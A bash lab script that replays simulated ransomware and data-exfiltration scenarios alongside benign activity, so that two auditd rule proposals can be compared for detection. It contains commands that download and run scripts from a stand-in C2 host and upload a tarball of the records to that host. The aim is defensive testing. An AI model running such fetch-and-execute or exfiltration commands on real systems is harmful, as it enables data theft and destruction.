#!/usr/bin/env bash
# scenarios.sh: LAB ONLY (disposable VM, root). Replays 3 malicious and 3 benign scenarios, plus a
# compressed "busy hour", while auditd records with BOTH proposed rule sets. Writes ./run/audit.log
# and ./run/windows.tsv (scenario, label, start, end) for evaluate.py.
set -euo pipefail
cd "$(dirname "$0")" || exit 1
SHARE=/srv/examplevet/lab7/share; C2=198.51.100.10; R=$PWD/run
as() { local u=$1; shift; env -i PATH=/usr/bin:/bin HOME=/tmp /usr/sbin/runuser -u "$u" -- bash -c "$*"; }
fresh() {
  ./setup_lab7.sh >/dev/null
  printf 'client C1000\npet record (fictional)\n' > "$SHARE/records/C1000.txt"   # canary for proposal B
  touch -d '-2 hours' "$SHARE/records/C1000.txt"; chown -R extit:extit /srv/examplevet/lab7
  chmod -R g+w /srv/examplevet/lab7; chgrp -R clinicstaff /srv/examplevet/lab7
}
run() {  # name label command...
  local name=$1 label=$2; shift 2; fresh
  auditctl -W "$SHARE" -p wa -k propB_share >/dev/null 2>&1 || true                    # re-add: the share was recreated
  auditctl -w "$SHARE" -p wa -k propB_share >/dev/null; sleep 1
  local s; s=$(date +%s.%N); as "$@" >/dev/null 2>&1 || true; sleep 1
  printf '%s\t%s\t%s\t%s\n' "$name" "$label" "$s" "$(date +%s.%N)" >> "$R/windows.tsv"; echo "done: $name"
}
getent group clinicstaff >/dev/null || groupadd clinicstaff
for u in extit alice; do id "$u" >/dev/null 2>&1 || useradd -M "$u"; usermod -aG clinicstaff "$u"; done
rm -rf "$R"; mkdir -p "$R" /var/log/audit; : > /var/log/audit/audit.log
# c2 for the download and upload scenarios
ip netns del c2 2>/dev/null || true
ip netns add c2; ip link add v-host type veth peer name v-c2 netns c2
ip addr add 10.20.0.5/24 dev v-host; ip link set v-host up; ip route add 198.51.100.0/24 dev v-host
ip -n c2 addr add $C2/24 dev v-c2; ip -n c2 link set v-c2 up; ip -n c2 route add 10.20.0.0/24 dev v-c2
ip netns exec c2 python3 -m http.server 8000 --bind $C2 --directory payload >/dev/null 2>&1 & c2pid=$!
# both proposals' rules
pkill -x auditd && sleep 1; auditd; sleep 1; auditctl -D >/dev/null
auditctl -a always,exit -F arch=b64 -S execve -k propA_exec >/dev/null                 # proposal A: every process start
# proposal B: writes/attribute changes on the share (added in run(), after each fresh copy)
sleep 1

run ransomware-fast  malicious extit "curl -s -o /tmp/u.sh http://$C2:8000/encryptor.sh && bash /tmp/u.sh $SHARE"
run ransomware-slow  malicious extit "curl -s -o /tmp/s.sh http://$C2:8000/slow.sh && bash /tmp/s.sh $SHARE 15"
run exfil-upload     malicious extit "tar czf /tmp/r.tgz -C $SHARE records && curl -s -T /tmp/r.tgz http://$C2:8000/r.tgz"
run records-migration benign   extit "find $SHARE -type f -exec sed -i 's/fictional/fictional, migrated/' {} +"
run vendor-update    benign    extit "curl -s -o /tmp/h.sh http://$C2:8000/update-helper.sh && bash /tmp/h.sh"
run front-desk-edits benign    alice "for f in $SHARE/records/C101[0-5].txt; do echo 'visit 2026-11-02 (fictional)' >> \$f; sleep 0.2; done"
# a compressed busy hour: 60 health checks, 120 front-desk saves, one backup
run busy-hour        benign    alice "for i in \$(seq 60); do df -h / >/dev/null; uptime >/dev/null; ss -tln >/dev/null; free -m >/dev/null; done; \
  for i in \$(seq 120); do f=$SHARE/letters/visit-\$i.txt; echo 'visit note (fictional)' > \$f; done; tar czf /tmp/bk.tgz -C $SHARE . "

auditctl -D >/dev/null; pkill -x auditd || true; kill "$c2pid" 2>/dev/null || true; ip netns del c2
sleep 1; cp /var/log/audit/audit.log "$R/audit.log"; rm -rf /srv/examplevet/lab7
echo "audit records: $(wc -l < "$R/audit.log") lines; windows in $R/windows.tsv"
